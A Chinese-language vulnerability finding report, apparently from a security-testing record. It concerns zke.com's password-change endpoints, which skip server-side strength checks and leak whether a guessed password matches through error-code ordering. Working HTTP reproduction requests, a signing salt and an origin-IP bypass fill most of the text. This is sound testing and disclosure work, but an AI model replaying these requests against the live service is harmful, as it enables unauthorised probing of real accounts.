# zke 改登录口令接口：服务端无强度校验 + 等值校验先于旧口令校验 → 免旧口令的口令猜测 oracle

来源：task#11 / finding_id=384（verdict=verified, status=confirmed）
目标：https://www.zke.com（App 网关 https://appapi.zke.com，源站 13.113.110.183）
定级：medium（logic / weak-password）

## 0. 结论先说

1. **强度缺失**：两个改密入口前端都有 `^(?=.*\d)(?=.*[a-zA-Z]).{8,20}$`，但服务端不校验。新口令设成单字符 `a` 在两个入口都返回 `{"code":"0","msg":"Success"}` 并**真实生效**。
2. **校验顺序错误（oracle）**：服务端先做「新口令 == 当前口令」判断，再做旧口令校验。因此提交**错误旧口令 + 猜测的新口令**时：
   - `110037 New password cannot be the same as the old password` → 猜测值 == 当前登录口令
   - `10011 Old password is incorrect` → 猜测值 != 当前登录口令
   无需知道旧口令即可在线判定口令猜测是否命中，且实测 5+ 次错误旧口令无锁定/无退避。
3. **不是免口令改密**：旧口令仍强制（错误旧口令 + 合法新口令 → 10011），所以别把这条当 ATO 用。它的价值是「账户可被降级到 1 字符口令」+「一条不经过登录面频控的口令确认通路」。

## 1. 前置条件

- 一枚**自控账户**的有效会话，来源：`POST https://appapi.zke.com/unified/app-auth/user/quick_login`
  - 头：`exchange-client: app`
  - body：`{"quicktoken":"<32hex>","time":"<毫秒>","sign":"<md5(按 key 排序的 key+value 裸拼 + 盐)>"}`（盐为 `jiaoyisuo@2017`；签名细节见库内 quicktoken 条目）
  - 注意：该会话被视作已过 2FA，但 **TTL 仅约 2–3 个请求**，每个改密请求前都要重新铸一次 token。
- 该账户已开启 GA（`googleStatus=1`）：每次请求都要带**当窗有效**的 6 位 TOTP（`googleCode`）。
- appapi 版 `loginPword` / `newLoginPword` 是**明文**；www 版是站点公开 `pwdPub` 的 **RSA(PKCS#1 v1.5)** 密文。
- 直连源站并保留 Host：`curl --noproxy '*' --resolve appapi.zke.com:443:13.113.110.183`，python 用 `trust_env=False`。

## 2. 服务端不校验新口令强度（appapi 明文入口）

```http
POST /unified/user/password_update_v4 HTTP/1.1
Host: appapi.zke.com
exchange-token: <quick_login 铸出的会话 token>
Content-Type: application/json

{"loginPword":"<当前正确口令>","newLoginPword":"a","googleCode":"<当窗正确 TOTP>","time":"<ms>","sign":"<md5(...)>"}
```

```http
HTTP/1.1 200
{"code":"0","msg":"Success","message":null,"data":null}
```

单字符 `a` 被接受。若服务端真有强度校验，这里应返回策略错误码，而不是 code 0。

## 3. 反证「已真实生效」

```http
POST /unified/user/password_update_v4 HTTP/1.1
Host: appapi.zke.com
exchange-token: <新铸 token>
Content-Type: application/json

{"loginPword":"WrongOld2026!x","newLoginPword":"a","googleCode":"<当窗正确 TOTP>","time":"<ms>","sign":"<md5(...)>"}
```

```http
{"code":"110037","msg":"New password cannot be the same as the old password"}
```

只有「`a` 已经是当前存储口令」才会报 110037 —— 证明第 2 步的弱口令真实落库。

## 4. www RSA 入口同样无强度校验

先取公钥：

```http
POST /fe-ex-api/common/public_info_v5 HTTP/1.1
Host: www.zke.com
Content-Type: application/json

{}
```

取 `data.pwdPub`（base64 DER）做 RSA PKCS#1 v1.5 加密，再：

```http
POST /fe-ex-api/encrypt/user/password_update HTTP/1.1
Host: www.zke.com
exchange-token: <新铸 token>
Content-Type: application/json

{"loginPword":"<RSA(pwdPub, 当前口令)>","newLoginPword":"<RSA(pwdPub, 'a')>","googleCode":"<当窗正确 TOTP>","uaTime":"<UTC yyyy-MM-dd HH:mm:ss>","time":"<ms>","sign":"<md5(...)>"}
```

```http
{"code":"0","msg":"Success"}
```

随后经 appapi 复原并复核，确认 www 侧也真实生效。

## 5. 口令 oracle：等值校验先于旧口令校验

固定一个**错误旧口令**，只变 `newLoginPword`：

```http
{"loginPword":"WrongOld2026!x","newLoginPword":"<猜测值>","googleCode":"<当窗正确 TOTP>","time":"<ms>","sign":"<md5(...)>"}
```

| 返回 | 含义 |
|---|---|
| `{"code":"110037","msg":"New password cannot be the same as the old password"}` | 猜测值 **==** 账户当前登录口令 |
| `{"code":"10011","msg":"Old password is incorrect"}` | 猜测值 **!=** 当前口令 |

旧口令是错的却先触发「新==旧」分支，说明等值比较在旧口令校验之前。无需旧口令即可在线判定口令猜测是否命中；实测 5+ 次错误旧口令无锁定、无 20002。

## 6. 复原（必做）

```json
{"loginPword":"a","newLoginPword":"<原口令>"}
→ {"code":"0","msg":"Success"}
```

复核：

```json
{"loginPword":"<原口令>","newLoginPword":"<原口令>"}
→ {"code":"110037"}
```

## 7. 判据与边界

- 强度部分成立判据：单字符新口令返回 `code 0`，且后续 `110037` 反证其已生效。
- oracle 部分成立判据：**固定错误旧口令**时，`110037 / 10011` 只随「新口令是否等于当前口令」分叉。
- 证伪条件：单字符新口令返回策略错误码；或错误旧口令下两个新口令都返回同一码（不随等值分叉）。
- 边界：旧口令强制成立 → **不是免旧口令改密**。另外单枚 quicktoken 直接改密不成立（改密接口要旧口令），本条的 quicktoken 只用来铸会话。

## 8. 失败时的常见原因

1. 会话过期/未登录：TTL 极短，必须每请求重新 `quick_login`。
2. TOTP 非当窗：`googleCode` 过期或复用窗口不对 → 非 0 业务码。
3. 签名错误：`sign` 需覆盖全部 body key、按 key 排序、`key+value` 裸拼后加盐。
4. www 入口传了明文：必须用当前 `pwdPub` 做 RSA PKCS#1 v1.5。
5. 本机有系统代理/TUN：不加 `--noproxy '*'` / `trust_env=False` 会拿到代理页或 TLS 异常，产生假阴性。
6. 忘记复原：账户被留在单字符口令态。